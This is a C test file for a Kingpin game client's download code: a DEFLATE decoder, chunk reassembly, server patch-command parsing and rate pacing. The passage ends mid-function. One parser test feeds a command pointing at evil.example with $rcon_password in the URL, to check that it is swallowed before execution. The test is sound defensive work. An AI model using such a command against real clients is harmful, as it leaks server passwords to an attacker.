/*
 * xdl_test.c: offline test of the kpded2 transfer code (fast-downloads branch): the raw DEFLATE decoder (src/engine/client/cl_inflate.c)
 * against vectors made by zlib (xdl_vectors.h, from gen_xdl_vectors.py), svc_xdownload reassembly (cl_xdl.c) with chunks in any order,
 * lost and repeated, the "\x7Fp" commands, the chunk picker and request pacing (cl_dlsched.c), the packet rate cap, and a simulated kpded2
 * download over a lossy link. No game, no network. All data is synthetic.
 * build-opt.cmd xdltest, then build-opt\xdltest\xdl_test.exe. Exit 0 when every check passes.
 */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include "../../src/engine/client/cl_xdl.h"
#include "../../src/engine/client/cl_dlsched.h"
#include "xdl_vectors.h"

static int	checks, failures;

#define CHECK(c, ...)	do { checks++; if (!(c)) { failures++; printf ("FAIL %s:%i: ", __FILE__, __LINE__); printf (__VA_ARGS__); printf ("\n"); } } while (0)

static unsigned Fnv (const unsigned char *d, int n)
{
	unsigned	h = 0x811c9dc5u;
	int			i;

	for (i = 0; i < n; i++)
		h = (h ^ d[i]) * 0x01000193u;
	return h;
}

static int B64 (const char *s, unsigned char *out)
{
	static const char	*a = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
	unsigned			v = 0;
	int					bits = 0, n = 0;

	for (; *s && *s != '='; s++)
	{
		const char	*p = strchr (a, *s);

		if (!p)
			continue;
		v = (v << 6) | (unsigned)(p - a);
		bits += 6;
		if (bits >= 8)
		{
			bits -= 8;
			out[n++] = (unsigned char)(v >> bits);
		}
	}
	return n;
}

static unsigned	rng = 12345;
static int Rand (void)
{
	rng = rng * 1103515245u + 12345u;
	return (int)((rng >> 8) & 0x7fffff);
}

/* ------------------------------------------------------------------------------------------------------------------------------------ */
/* a sink that hashes and counts, and keeps the bytes when asked */

typedef struct
{
	unsigned		hash;
	int				n;
	unsigned char	*keep;
	int				cap;
	int				fail_at;		// refuse once this many bytes were taken (0 = never)
} hsink_t;

static void HInit (hsink_t *h, unsigned char *keep, int cap)
{
	memset (h, 0, sizeof(*h));
	h->hash = 0x811c9dc5u;
	h->keep = keep;
	h->cap = cap;
}

static int HSink (void *ctx, const unsigned char *d, int len)
{
	hsink_t	*h = ctx;
	int		i;

	if (h->fail_at && h->n + len > h->fail_at)
		return 0;
	for (i = 0; i < len; i++)
		h->hash = (h->hash ^ d[i]) * 0x01000193u;
	if (h->keep && h->n + len <= h->cap)
		memcpy (h->keep + h->n, d, len);
	h->n += len;
	return 1;
}

/* decodes comp in pieces of step bytes (step 0: random sizes), with the caller holding the input as the engine does */
static int StreamDecode (const unsigned char *comp, int clen, int step, hsink_t *h)
{
	static inf_t	s;
	int				fed = 0, avail = 0, used, ret = INF_MORE;

	Inf_Init (&s);
	while (1)
	{
		int		add = step ? step : 1 + Rand () % 3000;

		avail += add;
		if (avail > clen)
			avail = clen;
		ret = Inf_Run (&s, comp + fed, avail - fed, &used, avail == clen, HSink, h);
		fed += used;
		if (ret != INF_MORE)
			return ret;
		if (avail == clen)
			return -999;		// cannot happen: final input gives END or an error
	}
}

static unsigned char	compbuf[200000];
static unsigned char	outbuf[200000];

static void TestInflateVectors (void)
{
	int		v, nv = sizeof(xdl_vectors) / sizeof(xdl_vectors[0]);
	static const int	steps[] = { 1, 2, 3, 7, 64, 1366, 4096, 0, 0, 0 };

	for (v = 0; v < nv; v++)
	{
		const xdl_vector_t	*x = &xdl_vectors[v];
		int					clen = B64 (x->b64, compbuf), n, k;
		hsink_t				h;

		n = Inf_Buffer (compbuf, clen, outbuf, sizeof(outbuf));
		CHECK (n == x->len && Fnv (outbuf, n) == x->hash, "%s: one piece: %d bytes (want %d), hash %08x (want %08x)", x->name, n, x->len,
			n > 0 ? Fnv (outbuf, n) : 0, x->hash);
		for (k = 0; k < (int)(sizeof(steps) / sizeof(steps[0])); k++)
		{
			HInit (&h, NULL, 0);
			n = StreamDecode (compbuf, clen, steps[k], &h);
			CHECK (n == INF_END && h.n == x->len && h.hash == x->hash, "%s: in pieces of %d: ret %d, %d bytes (want %d), hash %08x", x->name,
				steps[k], n, h.n, x->len, h.hash);
		}
		if (x->len > 10)
		{
			n = Inf_Buffer (compbuf, clen, outbuf, x->len - 1);
			CHECK (n == INF_ERR_SINK, "%s: an output one byte too small is refused: %d", x->name, n);
			if (clen > 4)
			{
				n = Inf_Buffer (compbuf, clen - 3, outbuf, sizeof(outbuf));
				CHECK (n < 0, "%s: cut short is an error: %d", x->name, n);
			}
		}
	}

	// the cpacket vector is exactly the messages it was made from
	{
		const xdl_vector_t	*x = NULL;
		int					clen, n;

		for (v = 0; v < nv; v++)
			if (!strcmp (xdl_vectors[v].name, "cpacket"))
				x = &xdl_vectors[v];
		clen = B64 (x->b64, compbuf);
		n = Inf_Buffer (compbuf, clen, outbuf, XDL_CPACKET_MAX);
		CHECK (n == (int)sizeof(xdl_cpacket_plain) && !memcmp (outbuf, xdl_cpacket_plain, n), "svc_cpacket content decodes byte for byte (%d)", n);
	}
}

/* bit writer for hand-made streams (bits go in lowest first; Huffman codes most significant bit first) */
typedef struct { unsigned char b[64]; int bit; } bw_t;
static void Put (bw_t *w, unsigned v, int n)
{
	int		i;
	for (i = 0; i < n; i++, w->bit++)
		if (v & (1u << i))
			w->b[w->bit >> 3] |= (unsigned char)(1 << (w->bit & 7));
}
static void PutCode (bw_t *w, unsigned code, int n)
{
	int		i;
	for (i = n - 1; i >= 0; i--)
		Put (w, (code >> i) & 1, 1);
}

static void TestInflateHandMade (void)
{
	static unsigned char	data[70000], stream[70100];
	int						i, n, pos = 0;
	bw_t					w;
	hsink_t					h;

	// two stored blocks (65535 + 4465 bytes), the largest a stored block holds
	for (i = 0; i < 70000; i++)
		data[i] = (unsigned char)Rand ();
	stream[pos++] = 0;							// BFINAL 0, BTYPE 00
	stream[pos++] = 0xff; stream[pos++] = 0xff; stream[pos++] = 0; stream[pos++] = 0;
	memcpy (stream + pos, data, 65535);
	pos += 65535;
	stream[pos++] = 1;							// BFINAL 1, BTYPE 00
	stream[pos++] = (unsigned char)(4465 & 0xff); stream[pos++] = (unsigned char)(4465 >> 8);
	stream[pos++] = (unsigned char)(~4465 & 0xff); stream[pos++] = (unsigned char)((~4465 >> 8) & 0xff);
	memcpy (stream + pos, data + 65535, 4465);
	pos += 4465;
	n = Inf_Buffer (stream, pos, outbuf, sizeof(outbuf));
	CHECK (n == 70000 && !memcmp (outbuf, data, 70000), "two stored blocks: %d", n);
	HInit (&h, NULL, 0);
	CHECK (StreamDecode (stream, pos, 1000, &h) == INF_END && h.hash == Fnv (data, 70000), "stored blocks in pieces");

	stream[3] ^= 1;
	CHECK (Inf_Buffer (stream, pos, outbuf, sizeof(outbuf)) == INF_ERR_STORED, "a stored length that does not match its complement");

	memset (&w, 0, sizeof(w));
	Put (&w, 1, 1);
	Put (&w, 3, 2);							// block type 3
	CHECK (Inf_Buffer (w.b, 2, outbuf, 16) == INF_ERR_BLOCKTYPE, "block type 3 is an error");

	// fixed block that starts with a match (length 3, distance 1): nothing to copy from
	memset (&w, 0, sizeof(w));
	Put (&w, 1, 1);
	Put (&w, 1, 2);							// fixed Huffman
	PutCode (&w, 1, 7);						// symbol 257 (length 3): 7-bit code 0000001
	PutCode (&w, 0, 5);						// distance code 0 (distance 1)
	PutCode (&w, 0, 7);						// end of block
	CHECK (Inf_Buffer (w.b, 4, outbuf, 16) == INF_ERR_DISTANCE, "a distance before the start is an error");

	// fixed block: 'A', then length 3 distance 1, end: "AAAA"
	memset (&w, 0, sizeof(w));
	Put (&w, 1, 1);
	Put (&w, 1, 2);
	PutCode (&w, 0x30 + 'A', 8);			// literals 0..143: 8-bit codes from 00110000
	PutCode (&w, 1, 7);
	PutCode (&w, 0, 5);
	PutCode (&w, 0, 7);
	n = Inf_Buffer (w.b, 5, outbuf, 16);
	CHECK (n == 4 && !memcmp (outbuf, "AAAA", 4), "fixed block literal + overlapping match: %d", n);

	// distance code 30 is not used
	memset (&w, 0, sizeof(w));
	Put (&w, 1, 1);
	Put (&w, 1, 2);
	PutCode (&w, 0x30 + 'A', 8);
	PutCode (&w, 1, 7);
	PutCode (&w, 30, 5);
	CHECK (Inf_Buffer (w.b, 5, outbuf, 16) == INF_ERR_CODE, "distance code 30 is an error");

	CHECK (Inf_Buffer (w.b, 0, outbuf, 16) == INF_ERR_TRUNCATED, "no input at all is cut short");
}

/* ------------------------------------------------------------------------------------------------------------------------------------ */

static void Shuffle (int *a, int n)
{
	int		i;

	for (i = n - 1; i > 0; i--)
	{
		int		j = Rand () % (i + 1), t = a[i];

		a[i] = a[j];
		a[j] = t;
	}
}

/* runs a whole transfer: chunk 0 with the header, the rest in a shuffled order with some sent twice; returns the last XDL_Chunk result */
static int Transfer (xdl_t *x, const unsigned char *stream, int stream_len, int blk, int size, int usize, hsink_t *h, char *err, int *dones)
{
	static int	order[200000];
	int			n, i, ret, nch;

	*dones = 0;
	if (XDL_Begin (x, 77, blk, size, usize, err, 128) < 0)
		return XDL_ERROR;
	nch = x->nchunks;
	ret = XDL_Chunk (x, 0, stream, nch ? (nch == 1 ? stream_len : XDL_CHUNK) : 0, 1000, HSink, h, err, 128);
	if (ret == XDL_DONE)
		(*dones)++;
	if (ret == XDL_ERROR)
		return ret;
	n = 0;
	for (i = 1; i < nch; i++)
	{
		order[n++] = i;
		if (Rand () % 7 == 0)
			order[n++] = i;		// a repeat
	}
	Shuffle (order, n);
	for (i = 0; i < n; i++)
	{
		int		c = order[i], len = c < nch - 1 ? XDL_CHUNK : stream_len - c * XDL_CHUNK;

		ret = XDL_Chunk (x, c, stream + c * XDL_CHUNK, len, 1000 + i, HSink, h, err, 128);
		if (ret == XDL_DONE)
			(*dones)++;
		if (ret == XDL_ERROR)
			return ret;
	}
	return ret;
}

static void TestXdl (void)
{
	static unsigned char	file[50000], got[50000];
	xdl_t					x;
	hsink_t					h;
	char					err[128];
	int						i, ret, dones, clen, v;
	const xdl_vector_t		*tv = NULL;

	memset (&x, 0, sizeof(x));
	for (i = 0; i < (int)sizeof(file); i++)
		file[i] = (unsigned char)(Rand () >> 3);

	// uncompressed, whole file
	HInit (&h, got, sizeof(got));
	ret = Transfer (&x, file, sizeof(file), 0, sizeof(file), 0, &h, err, &dones);
	CHECK (ret != XDL_ERROR && dones == 1 && h.n == (int)sizeof(file) && !memcmp (got, file, sizeof(file)),
		"uncompressed transfer in any order: dones %d, %d bytes, %s", dones, h.n, ret == XDL_ERROR ? err : "ok");
	CHECK (!x.active, "inactive when done");
	XDL_Free (&x);

	// uncompressed, resumed at 3 KB: the transfer is the file from 3072 on
	HInit (&h, got, sizeof(got));
	ret = Transfer (&x, file + 3072, sizeof(file) - 3072, -3, sizeof(file), 0, &h, err, &dones);
	CHECK (ret != XDL_ERROR && dones == 1 && h.n == (int)sizeof(file) - 3072 && !memcmp (got, file + 3072, h.n), "resumed transfer: %d bytes", h.n);
	XDL_Free (&x);

	// compressed: the text vector
	for (v = 0; v < (int)(sizeof(xdl_vectors) / sizeof(xdl_vectors[0])); v++)
		if (!strcmp (xdl_vectors[v].name, "text_l1"))
			tv = &xdl_vectors[v];
	clen = B64 (tv->b64, compbuf);
	HInit (&h, NULL, 0);
	ret = Transfer (&x, compbuf, clen, 0, clen, tv->len, &h, err, &dones);
	CHECK (ret != XDL_ERROR && dones == 1 && h.n == tv->len && h.hash == tv->hash, "compressed transfer in any order: %d bytes, %s", h.n,
		ret == XDL_ERROR ? err : "ok");
	XDL_Free (&x);

	// compressed and resumed at 2 KB: usize is the whole file, the stream gives the rest
	HInit (&h, NULL, 0);
	ret = Transfer (&x, compbuf, clen, -2, clen, tv->len + 2048, &h, err, &dones);
	CHECK (ret != XDL_ERROR && dones == 1 && h.n == tv->len && h.hash == tv->hash, "compressed resumed transfer: %d", h.n);
	XDL_Free (&x);

	// compressed, but the header's size is one byte more than the stream gives
	HInit (&h, NULL, 0);
	ret = Transfer (&x, compbuf, clen, 0, clen, tv->len + 1, &h, err, &dones);
	CHECK (ret == XDL_ERROR && strstr (err, "expected"), "a size that does not match the stream is an error: %s", err);
	XDL_Free (&x);

	// compressed data damaged in the middle
	compbuf[clen / 2] ^= 0x55;
	compbuf[clen / 2 + 1] ^= 0x33;
	HInit (&h, NULL, 0);
	ret = Transfer (&x, compbuf, clen, 0, clen, tv->len, &h, err, &dones);
	CHECK (ret == XDL_ERROR || h.hash != tv->hash, "damaged compressed data does not pass as the file (%s)", ret == XDL_ERROR ? err : "no error");
	XDL_Free (&x);

	// a write error stops it
	HInit (&h, NULL, 0);
	h.fail_at = 5000;
	ret = Transfer (&x, file, sizeof(file), 0, sizeof(file), 0, &h, err, &dones);
	CHECK (ret == XDL_ERROR && strstr (err, "write"), "write error: %s", err);
	XDL_Free (&x);

	// headers and chunks that make no sense
	CHECK (XDL_Begin (&x, 1, 0, 100, 0, err, 128) == 0 && x.nchunks == 1, "100 bytes: one chunk");
	CHECK (XDL_Chunk (&x, 1, file, 10, 0, HSink, &h, err, 128) == XDL_ERROR, "chunk number out of range");
	CHECK (XDL_Chunk (&x, 0, file, 99, 0, HSink, &h, err, 128) == XDL_ERROR, "short chunk: %s", err);
	XDL_Free (&x);
	CHECK (XDL_Begin (&x, 1, 0, 5000, 0, err, 128) == 0 && x.nchunks == 4, "5000 bytes: 4 chunks of 1366");
	CHECK (XDL_Chunk (&x, 1, file, 1000, 0, HSink, &h, err, 128) == XDL_ERROR, "a middle chunk must be full");
	XDL_Free (&x);
	CHECK (XDL_Begin (&x, 1, -10, 5000, 0, err, 128) == XDL_ERROR, "resume point past the end: %s", err);
	CHECK (XDL_Begin (&x, 1, 0, 0, 50, err, 128) == XDL_ERROR, "empty compressed transfer: %s", err);
	CHECK (XDL_Begin (&x, 1, 3, 5000, 0, err, 128) == XDL_ERROR, "a first packet must have blk <= 0");
	CHECK (XDL_Begin (&x, 1, 0, -5, 0, err, 128) == XDL_ERROR, "negative size");
	CHECK (XDL_Begin (&x, 1, 0, XDL_MAX_STREAM + 1, 0, err, 128) == XDL_ERROR, "too large: %s", err);
	CHECK (XDL_Begin (&x, 1, -2, 2048, 0, err, 128) == 0 && x.nchunks == 0, "nothing left after the resume point");
	HInit (&h, NULL, 0);
	CHECK (XDL_Chunk (&x, 0, file, 0, 0, HSink, &h, err, 128) == XDL_DONE && h.n == 0, "is done with the header");
	XDL_Free (&x);
	CHECK (XDL_Begin (&x, 1, 0, 0, 0, err, 128) == 0 && XDL_Chunk (&x, 0, file, 0, 0, HSink, &h, err, 128) == XDL_DONE, "an empty file");
	XDL_Free (&x);

	// round trip time: request at 1000, arrival at 1120 -> 170 (the patch adds 50 ms)
	XDL_Begin (&x, 1, 0, 5000, 0, err, 128);
	x.reqtime[2] = 1000;
	XDL_Chunk (&x, 2, file, XDL_CHUNK, 1120, HSink, &h, err, 128);
	CHECK (x.rtt == 170, "rtt %d", x.rtt);
	CHECK (XDL_Chunk (&x, 2, file, XDL_CHUNK, 1130, HSink, &h, err, 128) == XDL_IGNORED, "a repeat is ignored");
	x.recvd = 4;
	CHECK (XDL_Percent (&x) == 100, "percent capped: %d", XDL_Percent (&x));
	XDL_Free (&x);
}

static void TestCommands (void)
{
	xdl_pcmd_t	p;
	int			c[3] = { 5, 6, 700 };
	char		buf[64];

	CHECK (XDL_FormatRequest (buf, sizeof(buf), c, 3) == 15 && !strcmp (buf, "nextdl2 5 6 700"), "request: '%s'", buf);
	CHECK (XDL_FormatRequest (buf, sizeof(buf), c, 1) == 9 && !strcmp (buf, "nextdl2 5"), "one chunk: '%s'", buf);
	CHECK (XDL_FormatRequest (buf, 10, c, 3) == 9, "cut to the buffer: '%s'", buf);

	CHECK (XDL_ParsePatchCmd ("\x7fp dlr 250 1\n", &p) == XDL_P_DLR && p.a == 250 && p.b == 1, "dlr 250 1");
	CHECK (XDL_ParsePatchCmd ("\x7fp dlr 80", &p) == XDL_P_DLR && p.a == 80 && p.b == 0, "dlr 80");
	CHECK (XDL_ParsePatchCmd ("\x7fp dlr\n", &p) == XDL_P_DLR && p.a == 0, "dlr without a value");
	CHECK (XDL_ParsePatchCmd ("\x7fp cmp\n", &p) == XDL_P_CMP, "cmp");
	CHECK (XDL_ParsePatchCmd ("\x7fp error \"Your map differs\"\n", &p) == XDL_P_ERROR && !strcmp (p.text, "Your map differs"), "error: '%s'", p.text);
	CHECK (XDL_ParsePatchCmd ("\x7fp error plain text\n", &p) == XDL_P_ERROR && !strcmp (p.text, "plain text"), "error unquoted: '%s'", p.text);
	CHECK (XDL_ParsePatchCmd ("\x7fp fps 30\n", &p) == XDL_P_FPS && p.a == 30, "fps 30: %d", p.a);
	CHECK (XDL_ParsePatchCmd ("\x7fp fps\n", &p) == XDL_P_FPS && p.a == 0, "fps without value: %d", p.a);
	CHECK (XDL_ParsePatchCmd ("\x7fp upd 30\n", &p) == XDL_P_UPD && p.a == 30 && p.b == 0, "upd 30: %d %d", p.a, p.b);
	CHECK (XDL_ParsePatchCmd ("\x7fp upd 30 1\n", &p) == XDL_P_UPD && p.a == 30 && p.b == 1, "upd 30 1: %d %d", p.a, p.b);
	CHECK (XDL_ParsePatchCmd ("\x7fp upd\n", &p) == XDL_P_UPD && p.a == 0 && p.b == 0, "upd without value: %d", p.a);
	CHECK (XDL_ParsePatchCmd ("\x7fp snp\n", &p) == XDL_P_SNP, "snp");
	CHECK (XDL_ParsePatchCmd ("\x7fp kpxnet f7 0\n", &p) == XDL_P_KPXNET && p.a == 0xf7 && p.b == 0, "kpxnet f7 0: %x %d", p.a, p.b);
	CHECK (XDL_ParsePatchCmd ("\x7fp kpxnet ff 1\n", &p) == XDL_P_KPXNET && p.a == 0xff && p.b == 1, "kpxnet ff 1: %x %d", p.a, p.b);
	CHECK (XDL_ParsePatchCmd ("\x7fp kpxnet 7f\n", &p) == XDL_P_KPXNET && p.a == 0x7f && p.b == 0, "kpxnet 7f no dict: %x %d", p.a, p.b);
	CHECK (XDL_ParsePatchCmd ("\x7fp kpxnetx f7\n", &p) == XDL_P_OTHER, "kpxnetx is not kpxnet");
	CHECK (XDL_ParsePatchCmd ("\x7fp clk -450\n", &p) == XDL_P_CLK && p.a == -450, "clk -450: %d", p.a);
	CHECK (XDL_ParsePatchCmd ("\x7fp clk 1200\n", &p) == XDL_P_CLK && p.a == 1200, "clk 1200: %d", p.a);
	CHECK (XDL_ParsePatchCmd ("\x7fp clkx 100\n", &p) == XDL_P_OTHER, "clkx is not clk");
	CHECK (XDL_ParsePatchCmd ("\x7fp sndofs 12 4 3 1.0 3.0 420\n", &p) == XDL_P_KPXFX, "sndofs");
	CHECK (XDL_ParsePatchCmd ("\x7fp ckick 1 420 2\n", &p) == XDL_P_KPXFX, "ckick");
	CHECK (XDL_ParsePatchCmd ("\x7fp ckick 1 420 0 1\n", &p) == XDL_P_KPXFX, "ckick hold_air");
	CHECK (XDL_ParsePatchCmd ("\x7fp ckickend 1 160\n", &p) == XDL_P_KPXFX, "ckickend");
	CHECK (XDL_ParsePatchCmd ("\x7fp chold 2800 3000\n", &p) == XDL_P_KPXFX && !strcmp (p.text, "chold") && !strcmp (p.args, "2800 3000\n"), "chold active");
	CHECK (XDL_ParsePatchCmd ("\x7fp cround 4\n", &p) == XDL_P_KPXFX && !strcmp (p.text, "cround") && !strcmp (p.args, "4\n"), "cround");
	CHECK (XDL_ParsePatchCmd ("\x7fp vrfl 1\n", &p) == XDL_P_KPXFX && !strcmp (p.text, "vrfl") && !strcmp (p.args, "1\n"), "vrfl");
	CHECK (XDL_ParsePatchCmd ("\x7fp vrapi 1\n", &p) == XDL_P_KPXFX && !strcmp (p.text, "vrapi") && !strcmp (p.args, "1\n"), "vrapi");
	CHECK (XDL_ParsePatchCmd ("\x7fp chold 0 0\n", &p) == XDL_P_KPXFX && !strcmp (p.text, "chold"), "chold clear");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdl base https://dl.example.com/kingpin/\n", &p) == XDL_P_HTTPDL
		&& !strcmp (p.text, "httpdl") && p.args && !strcmp (p.args, "base https://dl.example.com/kingpin/\n"), "httpdl base");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdl   get maps/kpdm1.bsp 123456 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\n", &p) == XDL_P_HTTPDL
		&& !strcmp (p.text, "httpdl") && p.args && !strncmp (p.args, "get maps/kpdm1.bsp 123456 ", 26), "httpdl get trimmed");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdl get @kpx/pak0.pak 4096\n", &p) == XDL_P_HTTPDL
		&& !strcmp (p.text, "httpdl") && p.args && !strcmp (p.args, "get @kpx/pak0.pak 4096\n"), "httpdl get modstack");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdl base http://evil.example/$rcon_password\n", &p) == XDL_P_HTTPDL
		&& !strcmp (p.text, "httpdl"), "httpdl with $cvar still consumed before Cbuf_Execute");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdl\n", &p) == XDL_P_HTTPDL && !strcmp (p.text, "httpdl"), "httpdl bare never falls through");
	CHECK (XDL_ParsePatchCmd ("\x7fp httpdlx base https://dl.example.com/\n", &p) == XDL_P_OTHER, "httpdlx is not httpdl");
	CHECK (XDL_ParsePatchCmd ("\x7fp cmpx\n", &p) == XDL_P_OTHER, "cmpx is not cmp");
	CHECK (XDL_ParsePatchCmd ("say hello\n", &p) == XDL_P_NONE, "other stuffed text");
	CHECK (XDL_ParsePatchCmd ("\x7fpx", &p) == XDL_P_NONE, "needs the space");
	CHECK (XDL_ParsePatchCmd ("", &p) == XDL_P_NONE, "empty");
	CHECK (!strcmp (XDL_CONNECT_CAP, " cmp=1"), "the connect word");
	CHECK (!strcmp (XDL_CONNECT_FPS, " fps") && !strcmp (XDL_CONNECT_SNP, " snp"), "fps and snp connect words");
	CHECK (XDL_UpdateMsec (0, 10) == 100 && XDL_UpdateMsec (30, 30) == 33 && XDL_UpdateMsec (30, 10) == 99 && XDL_UpdateMsec (30, 15) == 66,
		"XDL_UpdateMsec: %d %d %d %d", XDL_UpdateMsec (0, 10), XDL_UpdateMsec (30, 30), XDL_UpdateMsec (30, 10), XDL_UpdateMsec (30, 15));
	CHECK (XDL_UpdateMsec (0, 5) == 0 && XDL_UpdateMsec (0, 300) == 0, "XDL_UpdateMsec out of range");
}

/* ------------------------------------------------------------------------------------------------------------------------------------ */

static void TestPicker (void)
{
	char	got[10] = {0};
	int		rt[10] = {0}, out[8], resent, n;

	n = DLS_PickChunks (10, got, rt, 5000, 2000, 50, 3, 0, out, &resent);
	CHECK (n == 3 && out[0] == 0 && out[1] == 1 && out[2] == 2 && !resent, "first three: %d (%d %d %d)", n, out[0], out[1], out[2]);
	CHECK (rt[0] == 5000 && rt[2] == 5000 && !rt[3], "request times set");
	n = DLS_PickChunks (10, got, rt, 5100, 2000, 50, 3, 0, out, &resent);
	CHECK (n == 3 && out[0] == 3, "next three skip the ones in flight: %d", out[0]);
	n = DLS_PickChunks (10, got, rt, 5100, 2000, 7, 4, 0, out, &resent);
	CHECK (n == 2 && out[0] == 6 && out[1] == 7, "window 7: six in flight, then two more fill it (%d)", n);
	got[0] = got[1] = 1;
	n = DLS_PickChunks (10, got, rt, 7200, 2000, 50, 4, 0, out, &resent);
	CHECK (n == 4 && out[0] == 2 && resent == 4, "after the timeout they are asked again and counted as repeats: %d, %d repeats", n, resent);
	memset (got, 1, 9);
	memset (rt, 0, sizeof(rt));
	got[4] = 0;
	rt[4] = 7200;
	n = DLS_PickChunks (10, got, rt, 7300, 2000, 50, 4, 0, out, &resent);
	CHECK (n == 0, "the last chunk waits while another is outstanding");
	n = DLS_PickChunks (10, got, rt, 7300, 2000, 50, 4, 1, out, &resent);
	CHECK (n == 1 && out[0] == 9, "unless the server allows it (dlr flag)");
	memset (got, 1, 10);
	CHECK (DLS_PickChunks (10, got, rt, 7300, 2000, 50, 4, 0, out, &resent) == 0, "all here: nothing");
}

static void TestController (void)
{
	dls_ctl_t	c;
	int			t, batches, chunks, got;

	DLS_CtlInit (&c, 0);
	CHECK (DLS_CtlRate (&c) == DLS_START_KB, "starts at %d KB/s", DLS_START_KB);
	// Fixed 4 KB pacing check at 100 KB/s (legacy DLS_CtlDue contract)
	c.rate = 100;
	for (t = 1, batches = 0; t <= 10000; t++)
		batches += DLS_CtlDue (&c, t);
	CHECK (batches >= 249 && batches <= 251, "100 KB/s: a 4 KB batch every 40 ms: %d in 10 s", batches);
	c.server_cap = 50;
	for (t = 10001, batches = 0; t <= 20000; t++)
		batches += DLS_CtlDue (&c, t);
	CHECK (batches >= 124 && batches <= 126 && DLS_CtlRate (&c) == 50, "server cap 50 KB/s: %d", batches);
	c.server_cap = 250;
	c.user_cap = 20;
	CHECK (DLS_CtlRate (&c) == 20 && DLS_CtlWindow (&c, 1) == 15 && DLS_CtlWindow (&c, 0) == 20, "user cap and windows");

	// Dynamic byte-budget pacing (DLS_CtlAvail / DLS_CtlSpend) hits 1000 KB/s and 4000 KB/s accurately at 100 pps
	DLS_CtlInit (&c, 0);
	c.server_cap = 4000;
	c.rate = 1000;
	for (t = 10, chunks = 0; t <= 10000; t += 10)
	{
		got = DLS_CtlAvail (&c, t, XDL_CHUNK, XDL_MAX_PER_PACKET);
		DLS_CtlSpend (&c, got, XDL_CHUNK);
		chunks += got;
	}
	CHECK (chunks * XDL_CHUNK / 10240.0 > 980 && chunks * XDL_CHUNK / 10240.0 < 1020,
		"1000 KB/s dynamic budget over 10 s: %.1f KB/s (%d chunks)", chunks * XDL_CHUNK / 10240.0, chunks);

	DLS_CtlInit (&c, 0);
	c.server_cap = 4000;
	c.rate = 4000;
	for (t = 10, chunks = 0; t <= 10000; t += 10)
	{
		got = DLS_CtlAvail (&c, t, XDL_CHUNK, XDL_MAX_PER_PACKET);
		DLS_CtlSpend (&c, got, XDL_CHUNK);
		chunks += got;
	}
	CHECK (chunks * XDL_CHUNK / 10240.0 > 3850 && chunks * XDL_CHUNK / 10240.0 <= 4100,
		"4000 KB/s dynamic budget over 10 s: %.1f KB/s (%d chunks)", chunks * XDL_CHUNK / 10240.0, chunks);

	// a long pause caps burst credit (no flood)
	DLS_CtlInit (&c, 0);
	c.server_cap = 4000;
	got = DLS_CtlAvail (&c, 100000, XDL_CHUNK, XDL_MAX_PER_PACKET);
	CHECK (got >= 3 && got <= 10, "pause burst capped at ~50 ms of start rate (%d chunks)", got);
	DLS_CtlSpend (&c, got, XDL_CHUNK);
	CHECK (DLS_CtlAvail (&c, 100000, XDL_CHUNK, XDL_MAX_PER_PACKET) == 0, "no second burst at same timestamp");

	// DLS_CtlPrime primes immediate chunk 1..N burst when chunk 0 arrives
	DLS_CtlInit (&c, 1000);
	c.server_cap = 4000;
	DLS_CtlPrime (&c, 1000, XDL_CHUNK, XDL_MAX_PER_PACKET);
	got = DLS_CtlAvail (&c, 1000, XDL_CHUNK, XDL_MAX_PER_PACKET);
	CHECK (got >= 3 && got <= XDL_MAX_PER_PACKET, "DLS_CtlPrime primes %d chunks immediately", got);

	// fast slow-start without loss: x1.75 per quarter-window, held to server cap
	DLS_CtlInit (&c, 0);
	c.server_cap = 4000;
	DLS_CtlCount (&c, 50, 0, 187);
	CHECK (c.rate > 437 && c.rate < 438, "no loss slow-start: 250 -> 437.5 (%g)", c.rate);
	DLS_CtlCount (&c, 65, 0, 328);
	CHECK (c.rate > 765 && c.rate < 766, "437.5 -> 765.6 (%g)", c.rate);
	DLS_CtlCount (&c, 65, 0, 574);
	DLS_CtlCount (&c, 65, 0, 1000);
	DLS_CtlCount (&c, 65, 0, 1750);
	CHECK (c.rate == 4000, "reaches 4000 KB/s server cap swiftly (%g)", c.rate);
	// 30% loss: cut by 20% (the most), exits slow-start (phase = 0)
	c.server_cap = 500;
	c.rate = 250;
	c.phase = -1;
	DLS_CtlCount (&c, 100, 30, 99);
	CHECK (c.rate == 200 && c.phase == 0, "30%% loss: 250 -> 200 (%g)", c.rate);
	DLS_CtlCount (&c, 100, 0, 99);
	CHECK (c.rate == 215, "after loss: +15 (%g)", c.rate);
	DLS_CtlCount (&c, 100, 12, 99);
	CHECK (c.rate > 193.4f && c.rate < 193.6f, "12%% loss after growth: cut by 10%% (%g)", c.rate);
	c.rate = 61;
	DLS_CtlCount (&c, 100, 50, 99);
	CHECK (c.rate == DLS_MIN_KB, "not below %d (%g)", DLS_MIN_KB, c.rate);
	// early loss evaluation (12+ repeats over 10%)
	DLS_CtlInit (&c, 0);
	DLS_CtlCount (&c, 25, 14, 187);
	CHECK (c.sent == 0 && c.rate < DLS_START_KB, "14 repeats out of 25: evaluated at once (%g)", c.rate);
	CHECK (DLS_CtlTimeout (&c) == DLS_FIRST_TIMEOUT_MS, "first timeout");
	c.rtt = 140;
	CHECK (DLS_CtlTimeout (&c) == 140, "then the measured one");
}

/* the client's packet rate cap: a pump that runs every millisecond for 10 s sends at most download_pps packets a second */
static void TestPps (void)
{
	int		pps, t, last = -100000, sent, maxsec, sec, insec;

	CHECK (DLS_ClampPps (0) == DLS_DEFAULT_PPS && DLS_ClampPps (-3) == DLS_DEFAULT_PPS, "0 or less: the default %d", DLS_DEFAULT_PPS);
	CHECK (DLS_ClampPps (5) == DLS_MIN_PPS && DLS_ClampPps (1000) == DLS_MAX_PPS && DLS_ClampPps (60) == 60, "clamped");
	for (pps = 30; pps <= 120; pps += 30)
	{
		sent = maxsec = insec = 0;
		sec = 0;
		last = -100000;
		for (t = 0; t < 10000; t++)
		{
			if (t / 1000 != sec)
			{
				sec = t / 1000;
				insec = 0;
			}
			if (DLS_PacketDue (t, last, pps))
			{
				last = t;
				sent++;
				if (++insec > maxsec)
					maxsec = insec;
			}
		}
